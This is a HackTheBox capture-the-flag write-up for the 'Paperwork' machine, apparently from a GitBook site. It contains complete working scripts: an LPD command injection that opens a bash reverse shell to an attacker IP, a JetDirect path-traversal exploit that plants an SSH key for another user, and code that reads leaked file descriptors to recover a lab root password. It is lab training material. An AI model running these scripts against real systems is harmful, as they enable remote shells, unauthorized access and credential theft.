---
title: "Paperwork HackTheBox Writeup: LPD Injection and JetDirect Traversal"
description: >-
  Paperwork HackTheBox Linux writeup covering LPD command injection, JetDirect
  path traversal, and Unix socket file descriptor leakage.
hidden: true
icon: linux
layout:
  title:
    visible: true
---

# Paperwork

{% embed url="https://app.hackthebox.com/machines/Paperwork?" %}

{% hint style="warning" %}
**Skills:**

* LPD command injection
* HP JetDirect path traversal
* Unix socket file descriptor leakage
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (552).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (553).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Identify exposed TCP services with a full port scan.

#### TCP scan

{% code overflow="wrap" %}
```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.248.117 -oG allPorts
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (567).png" alt=""><figcaption></figcaption></figure>

#### Service and version scan

The scan identifies ports `22`, `80`, and `1515`.

```bash
nmap -sCV -p22,80,1515 10.129.248.117 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (580).png" alt=""><figcaption></figcaption></figure>

Add the target domain to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
10.129.248.117 paperwork.htb
```
{% endcode %}

#### Port 80

{% embed url="http://paperwork.htb/" %}

The website exposes the Intake Portal.

<figure><img src="../../../.gitbook/assets/image (581).png" alt=""><figcaption></figcaption></figure>

The portal provides a ZIP archive containing the following service code.

### Port 1515: LPD command injection

{% code overflow="wrap" %}
```bash
import socket
import threading
import subprocess

VALID_QUEUE = os.environ.get("LPD_QUEUE")

class LpdHandler(threading.Thread):

    def __init__(self, sock, addr):
        super().__init__()
        self.sock = sock
        self.addr = addr
        self.id = f"[lpd-{addr[1]}]"

    def run(self):
        try:
            data = self.sock.recv(1024)
            if not data: return
            
            command = data[0]
            
            if command == 2:
                self.handle_print_job(data)
            elif command in (3, 4):
                self.sock.send(b"Archive_Printer is ready and printing.\n")
                
        except Exception as e:
            print(f"{self.id} Error: {e}")
        finally:
            self.sock.close()

    def handle_print_job(self, data):
        queue = data[1:].decode().strip()
        
        if queue not in VALID_QUEUE:
            print(f"{self.id} Rejected: Invalid queue '{queue}'")
            self.sock.send(b'\x01') 
            return
        print(f"{self.id} Accepted job for queue: {queue}")
        while True:
            chunk = self.sock.recv(1024)
            if not chunk: break
            
            subcommand = chunk[0]
            self.sock.send(b'\x00') 
            parts = chunk[1:].decode(errors='ignore').split()
            if not parts: continue
            
            size = int(parts[0])
            content = b""
            while len(content) < size:
                content += self.sock.recv(size - len(content) + 1)
            
            decoded_content = content.decode(errors='ignore')
            
            job_name = "Unknown"
            for line in decoded_content.split('\n'):
                line = line.strip()
                if line.startswith('J'):
                    job_name = line[1:]
                    break
            
            print(f"{self.id} Executing archive for: {job_name}")
            subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
            
            self.sock.send(b'\x00') 
            self.sock.send(b'\x00')
            while self.sock.recv(4096):
                pass
            break

class LpdServer:

    def __init__(self, ip='0.0.0.0', port=1515):
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.bind((ip, port))
        self.server.listen(100)
        print(f"[*] LPD Server listening on {port}")
        
        
    def run(self):
        while True:
            sock, addr = self.server.accept()
            LpdHandler(sock, addr).start()

if __name__ == "__main__":
    LpdServer(port=1515).run()
```
{% endcode %}

#### Root cause

The server passes `job_name` directly to a shell command. The value comes from the control file's `J` field. An attacker can close the quoted string and inject a second command.

{% code overflow="wrap" %}
```bash
       subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```
{% endcode %}

Use the following script to send the complete payload.

{% code overflow="wrap" %}
```bash
import socket

TARGET = "10.129.248.117"       # Target IP address
PORT   = 1515
LHOST  = "10.10.15.2"           # Attacker VPN IP address
LPORT  = 4444

# Injected command: reverse shell
cmd = f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"
job_name = f"test'; {cmd} ; echo '"

control_content = f"J{job_name}\nHattacker\n"
control_bytes = control_content.encode()
size = len(control_bytes)

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET, PORT))

# 1. "Receive job" command with an empty queue
s.send(b"\x02\n")

# 2. "Receive control file" subcommand
header = f"\x02{size} cfA001\n".encode()
s.send(header)
print("ACK header:", s.recv(1024))

# 3. Send the malicious control file
s.send(control_bytes)

# 4. Receive the final acknowledgements
print("ACK final:", s.recv(1024))

s.close()
```
{% endcode %}

Start a listener on the attacker machine.

{% code overflow="wrap" %}
```bash
nc -nvlp 4444
```
{% endcode %}

The injected command returns a shell as `lp`.

<figure><img src="../../../.gitbook/assets/image (587).png" alt=""><figcaption></figcaption></figure>

Stabilize the shell with a TTY upgrade.

{% code overflow="wrap" %}
```bash
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```
{% endcode %}

### Privilege escalation

Confirm that the `root` and `archivist` users have interactive shells.

{% code overflow="wrap" %}
```bash
cat /etc/passwd | grep /bin/bash
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (593).png" alt=""><figcaption></figcaption></figure>

**CVE-2017-2741**

The local port `9100` is open.

{% code overflow="wrap" %}
```bash
netstat -tuln
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (594).png" alt=""><figcaption></figcaption></figure>

Port `9100` runs HP JetDirect. Forward it to the attacker machine with Chisel.

{% code overflow="wrap" %}
```bash
./chisel client 10.10.15.2:8888 R:9100:127.0.0.1:9100
```
{% endcode %}

Run the Chisel server on the attacker machine.

{% code overflow="wrap" %}
```bash
./chisel server -p 8888 -reverse
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (595).png" alt=""><figcaption></figcaption></figure>

The following checks confirm JetDirect access.

{% embed url="https://www.pentestpad.com/port-exploit/port-9100-printermetrics-jetdirect-protocol" %}

{% code overflow="wrap" %}
```bash
# Read the current display message
nmap --script pjl-ready-message -p 9100 127.0.0.1

# Set it (demonstrates unauthenticated control)
nmap --script pjl-ready-message --script-args pjl_ready_message="TESTING" -p 9100 127.0.0.1
```
{% endcode %}

The response confirms the JetDirect service.

<figure><img src="../../../.gitbook/assets/image (599).png" alt=""><figcaption></figcaption></figure>

Query the printer status without authentication.

{% code overflow="wrap" %}
```bash
printf '@PJL INFO ID\r\n' | nc 127.0.0.1 9100
printf '@PJL INFO CONFIG\r\n' | nc 127.0.0.1 9100
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (602).png" alt=""><figcaption></figcaption></figure>

This behavior is tracked as **CVE-2017-2741**.

#### Generate an SSH key pair

On the attacker machine, generate an SSH key pair.

{% code overflow="wrap" %}
```bash
# Generate an SSH key pair
ssh-keygen -t rsa -b 4096 -f ~/.ssh/paperwork_key -N ""

# Copy the public key into the exploit script
cat ~/.ssh/paperwork_key.pub
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (603).png" alt=""><figcaption></figcaption></figure>

#### Create the JetDirect exploit script

On the target, as `lp`, create the exploit script.

{% code overflow="wrap" %}
```bash
nano /tmp/jetdirect_exploit.py
```
{% endcode %}

{% code overflow="wrap" %}
```bash
#!/usr/bin/env python3
"""
HP JetDirect Path Traversal Exploit
Uploads SSH public key to archivist's .ssh/authorized_keys
"""

import socket

# ==============================================
# Replace this value with your public key
PUBKEY = """ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQDBk6LoCmdhIv7pmegs/NrdG4g25m7SgwN530gi5YiyxZykKDtd6/4xo765MJcTH+4UEgkK6FaaqYMlVAe4xNa1RvIEU4zxfvzAadFNf45Pp37N3ReOP6hX8Me1dYgH83ZR164XloaTfkyJYRxxXDcv6RCCIDzbdO/T5r+UYg4+Cj1lmdUqS0L773DRx/magy0Y5R+dadQLxjYIuPqVR8mvUrRi0xxEXY0ybjGdUzrrUd5TSk0ZBR3838oNOCvESpRk0+VT0K7FWTIoohkcSIZkKOvjqzIDk4zlGkHtkPTZEEUE9e5oxLP34FiQd2KINYoKw/yIrGMavdefNh9AelQqS8KMReFCCYX9k+nilVBr8hnbLzafXlKKvhd8ZJsz8sAFkDHSql+Lg9yluCwwjhhdssBH3oc118JDaxSRQsWXZSaqQvsP+VNwbtt5RivNtDyMiqsnoZWn49pKApEf6/TO4nA+ZM3yZ/Kst0Ypv4p95B161c5wgrk8wkEJksepuqFL9wxND8c+iXppw9ivffuNAxDnW0V8px+B9qgIqyh9GWvg+ue4zvLIb4tmhJtQs68g6M7Ap0pqlRFkn+JDtKdvZD3lok/zs9ChDEBxniF9haNvahUTcOWeiTNh7JLi4b9VXXR1KAaLZRmgnN4tsVrkRjP7j8b44ISUaj71P/xGvQ== jordan@parrot
"""
# ==============================================

# Configuration
HOST = "127.0.0.1"
PORT = 9100

# Path traversal payload that escapes the printer directory
target_path = r'0:\..\..\..\home\archivist\.ssh\authorized_keys'

def exploit():
    print(f"[*] Target: {HOST}:{PORT}")
    print(f"[*] Writing to: {target_path}")
    print(f"[*] Key length: {len(PUBKEY)} bytes")
    
    # Build the PJL FSDOWNLOAD command
    header = f'@PJL FSDOWNLOAD NAME="{target_path}" SIZE={len(PUBKEY)}\r\n'
    
    # Send the payload
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((HOST, PORT))
        s.send(header.encode() + PUBKEY.encode())
        response = s.recv(1024)
        s.close()
        
        print(f"[*] Server response: {response}")
        
        if response and b"OK" in response:
            print("[✓] SUCCESS! SSH key installed.")
            print(f"\n[*] Now connect with:")
            print(f"    ssh -i ~/.ssh/paperwork_key archivist@{HOST}")
            return True
        else:
            print("[✗] The upload failed.")
            return False
            
    except Exception as e:
        print(f"[!] Error: {e}")
        return False

if __name__ == "__main__":
    exploit()
```
{% endcode %}

#### Run the exploit

Run the script on the target as `lp`.

```bash
# Make the script executable
chmod +x /tmp/jetdirect_exploit.py

# Run the script
python3 /tmp/jetdirect_exploit.py
```

<figure><img src="../../../.gitbook/assets/image (608).png" alt=""><figcaption></figcaption></figure>

Connect as `archivist` from the attacker machine. Use the private key created earlier.

{% code overflow="wrap" %}
```bash
ssh -i ~/.ssh/paperwork_key archivist@10.129.248.117
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (612).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

<figure><img src="../../../.gitbook/assets/image (626).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

Filter running processes for `paperwork`. This reveals a Python daemon.

{% code overflow="wrap" %}
```bash
ps aux | grep paper
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (653).png" alt=""><figcaption></figcaption></figure>

The daemon runs from `/usr/bin/paperwork-daemon`.

* /usr/bin/paperwork-daemon

{% code overflow="wrap" %}
```bash
#!/usr/bin/python3
import socket, os, array, hashlib
import zipfile
import shutil

try:
    admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)
except Exception:
    os._exit(1)

LOG_PATH = "/home/archivist/printer/logs/commands.log"

def get_admin_secret():
    data = os.pread(admin_fd, 1024, 0).decode().strip()
    if "ADMIN_PASSWORD=" in data:
        return data.split("ADMIN_PASSWORD=")[1].split("\n")[0]
    return data

def scan_for_malice():
    if not os.path.exists(LOG_PATH):
        return False
    with open(LOG_PATH, 'r') as f:
        content = f.read().upper()
        if any(trigger in content for trigger in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"]):
            return True
    return False

def trigger_lockdown(conn):
    try:
        log_fd = os.open(LOG_PATH, os.O_RDONLY)
        evidence_bundle = array.array("i", [log_fd, admin_fd])
        msg = b"ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED."
        conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])

        zip_path = "/root/quarantine/evidence.zip"
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            zipf.write(LOG_PATH, arcname="commands.log")


        with open(LOG_PATH, 'w') as f:
            f.truncate(0)

        os.close(log_fd)
    except:
        pass

def main():
    socket_path = "/run/paperwork/mgmt.sock"
    if os.path.exists(socket_path): os.remove(socket_path)
    if not os.path.exists("/run/paperwork"): os.makedirs("/run/paperwork")

    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.bind(socket_path)
    os.chmod(socket_path, 0o660)
    os.chown(socket_path, 0, 1000) 
    s.listen(5)

    while True:
        conn, _ = s.accept()
        
        if scan_for_malice():
            trigger_lockdown(conn)
        else:
            secret = get_admin_secret()
            token = hashlib.sha256(f"SYSTEM_CLEAN:{secret}".encode()).hexdigest()
            conn.sendall(f"STATUS: SYSTEM_CLEAN\nSIGNATURE: {token}\n".encode())
            
        conn.close()

if __name__ == "__main__":
    main()
```
{% endcode %}

The daemon reads JetDirect commands from this log file.

{% code overflow="wrap" %}
```bash
cat /home/archivist/printer/logs/commands.log
```
{% endcode %}

Send a `FSQUERY` command to create a malicious log entry.

{% code overflow="wrap" %}
```bash
python3 -c "
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('127.0.0.1', 9100))
s.send(b'@PJL FSQUERY NAME=\"0:\"\r\n')
print(s.recv(1024))
s.close()
"

```
{% endcode %}

The command is recorded in the log.

{% code overflow="wrap" %}
```bash
[127.0.0.1] connected
Command: @PJL FSQUERY NAME="0:"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (658).png" alt=""><figcaption></figcaption></figure>

### The vulnerability

The root-owned daemon opens `/etc/paperwork/admin_pins.conf`. When it detects a malicious command in the logs, it passes the open file descriptor to every client connecting to `/run/paperwork/mgmt.sock`.

This works because:

* File descriptors bypass filesystem permission checks after they are opened.
* The `archivist` group can access the Unix socket.
* `archivist` triggers forensic mode with JetDirect `FSQUERY`.

### Exploitation

#### Generate a malicious log entry

{% code overflow="wrap" %}
```bash
python3 -c "
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('127.0.0.1', 9100))
s.send(b'@PJL FSQUERY NAME=\"0:\"\r\n')
print(s.recv(1024))
s.close()
"
```
{% endcode %}

#### Read the leaked file descriptors

{% code overflow="wrap" %}
```bash
cat > /tmp/get_root.py << 'EOF'
#!/usr/bin/env python3
import socket, array, os

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock")

msg, ancdata, _, _ = s.recvmsg(4096, socket.CMSG_LEN(2 * 4))

fds = array.array("i")
for _, _, data in ancdata:
    if len(data) >= 4:
        fds.frombytes(data)

for fd in fds:
    print(os.pread(fd, 4096, 0).decode())
EOF

chmod +x /tmp/get_root.py
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (680).png" alt=""><figcaption></figcaption></figure>

The leaked configuration exposes the administrator password:

* ApparelMortuaryCedar22

Use the recovered password to authenticate as `root`.

### Flag root.txt

<figure><img src="../../../.gitbook/assets/image (688).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (689).png" alt="" width="297"><figcaption></figcaption></figure>
